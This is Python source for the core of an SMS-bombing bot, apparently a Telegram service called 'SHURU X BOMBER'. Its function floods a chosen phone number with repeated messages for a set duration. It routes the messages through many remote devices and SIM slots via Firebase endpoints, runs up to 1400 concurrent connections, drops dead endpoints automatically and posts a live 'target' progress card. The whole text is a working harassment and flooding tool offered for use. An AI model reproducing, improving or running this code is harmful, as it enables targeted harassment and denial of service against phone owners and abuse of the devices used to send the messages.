async def run_ultra_blast(
    bot: "Bot",
    chat_id: int,
    uid: int,
    number: str,
    message: str,
    duration_secs: int,
    devices: list,
    progress_msg_id: int,
    session_obj: "UserSession",
    speed_label: str = "⚡ TURBO",
    speed: float = SPEED_DEFAULT
):
    """
    ULTRA FIRE ENGINE v2 — CUSTOM SMS BLASTER
    -----------------------------------------
    • Har device/sim ko ek cycle me HITS_PER_DEVICE (5) baar hit karta hai
    • Continuous worker-pool: koi gather barrier nahi, engine kabhi rukta nahi
    • User jitna duration select kare, utni der tak non-stop firing chalti hai
    • Dead Firebase endpoints auto-blacklist + live speed/cycle UI
    """
    start_time = time.time()
    end_time = start_time + max(5, duration_secs)
    total_sent = 0
    total_failed = 0
    cursor = 0
    stat_lock = asyncio.Lock()
    cursor_lock = asyncio.Lock()
    perm_dead = set()
    err_counts = defaultdict(int)

    writable_targets = []
    other_targets = []
    for dev in devices:
        fb_url = dev.get("fb_url", "")
        dev_id = dev.get("dev_id", "")
        if not fb_url or not dev_id:
            continue
        sim_slots = _extract_sim_slots(dev.get("sims", []))
        bucket = writable_targets if dev.get("writable") else other_targets
        for sim in sim_slots:
            bucket.append((fb_url, dev_id, sim))

    targets = writable_targets + other_targets
    if not targets:
        return 0, 0

    n_targets = len(targets)
    cycle_len = n_targets * _HITS_PER_DEVICE

    async def _next_target():
        nonlocal cursor
        async with cursor_lock:
            for _ in range(cycle_len):
                i = cursor % cycle_len
                cursor += 1
                t_idx = i % n_targets
                if t_idx not in perm_dead:
                    return t_idx
            return None

    connector = aiohttp.TCPConnector(
        limit=1400, limit_per_host=0, ssl=_SSL_CTX,
        enable_cleanup_closed=True, ttl_dns_cache=300
    )
    async with aiohttp.ClientSession(connector=connector) as sess:

        async def worker():
            nonlocal total_sent, total_failed
            while time.time() < end_time:
                if session_obj.cancelled:
                    return
                if len(perm_dead) >= n_targets:
                    return
                t_idx = await _next_target()
                if t_idx is None:
                    await asyncio.sleep(0.05)
                    continue
                fb_url, dev_id, sim = targets[t_idx]
                ok, is_dead, err_tag = await ultra_send_sms(
                    sess, fb_url, dev_id, sim, number, message
                )
                async with stat_lock:
                    if ok:
                        total_sent += 1
                    else:
                        total_failed += 1
                        err_counts[err_tag] += 1
                    if is_dead:
                        perm_dead.add(t_idx)
                if speed > 0:
                    await asyncio.sleep(speed)

        async def progress():
            last = 0.0
            while time.time() < end_time:
                if session_obj.cancelled and (total_sent + total_failed) == 0:
                    return
                await asyncio.sleep(1.0)
                now = time.time()
                if now - last < 1.0:
                    continue
                last = now
                elapsed = max(0.1, now - start_time)
                left = max(0, int(end_time - now))
                done = total_sent + total_failed
                rate = int(done / elapsed)
                live = n_targets - len(perm_dead)
                passes = cursor // max(1, n_targets)
                cycle_no = passes // _HITS_PER_DEVICE + 1
                pass_no = passes % _HITS_PER_DEVICE + 1
                frac = min(1.0, elapsed / max(1, duration_secs))
                bar = ui_bigbar(frac, 14)
                per_dev = total_sent // max(1, n_targets)
                txt = (
                    f"💥 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ ⚡ 𝗨𝗟𝗧𝗥𝗔 𝗙𝗜𝗥𝗘\n"
                    "<code>╭──────────────────────────╮</code>\n"
                    f"<code>│</code> 🎯 <b>Target</b> ▸ <code>{mask_number(number)}</code>\n"
                    f"<code>│</code> 🔥 <b>Mode</b>   ▸ <b>{_HITS_PER_DEVICE}× HIT / DEVICE</b>\n"
                    f"<code>│</code> ⚡ <b>Speed</b>  ▸ {speed_label}\n"
                    "<code>╰──────────────────────────╯</code>\n\n"
                    f"{ui_frame()} <b>𝗟𝗜𝗩𝗘 𝗙𝗜𝗥𝗘 𝗥𝗨𝗡𝗡𝗜𝗡𝗚...</b>\n"
                    f"  ▪ ✅ <b>Delivered</b> ▸ <b>{total_sent:,}</b>  <i>({per_dev}/device avg)</i>\n"
                    f"  ▪ ❌ <b>Failed</b>    ▸ <b>{total_failed:,}</b>\n"
                    f"  ▪ 🚀 <b>Rate</b>      ▸ <b>{rate:,}/s</b>\n"
                    f"  ▪ 🔁 <b>Cycle</b>     ▸ <b>{cycle_no}</b>  •  pass <b>{pass_no}/{_HITS_PER_DEVICE}</b>\n"
                    f"  ▪ 📡 <b>Devices</b>   ▸ <b>{live:,}</b> / <b>{n_targets:,}</b> live\n\n"
                    f"⏱ <code>{bar}</code> <b>{int(frac*100)}%</b>  •  {fmt_duration(left)} left\n"
                    f"🛑 <i>Stop dabao blast rokne ke liye</i>"
                )
                try:
                    await bot.edit_message_text(
                        chat_id=chat_id, message_id=progress_msg_id,
                        text=txt, reply_markup=stop_send_kb(), parse_mode="HTML"
                    )
                except Exception:
                    pass

        workers = [asyncio.create_task(worker()) for _ in range(_ULTRA_WORKERS)]
        prog_task = asyncio.create_task(progress())
        try:
            await asyncio.gather(*workers)
        finally:
            prog_task.cancel()
            for w in workers:
                if not w.done():
                    w.cancel()

    if total_sent == 0 and err_counts:
        top_errs = ", ".join(f"{k}:{v}" for k, v in sorted(err_counts.items(), key=lambda x: -x[1])[:3])
        session_obj.error_summary = top_errs

    # final stats snapshot for completion card
    session_obj.extra = {
        "devices": n_targets,
        "live": n_targets - len(perm_dead),
        "cycles": cursor // max(1, n_targets * _HITS_PER_DEVICE),
        "per_dev": total_sent // max(1, n_targets),
    }
    return total_sent, total_failed
# ===== END ULTRA ENGINE =====
E =====
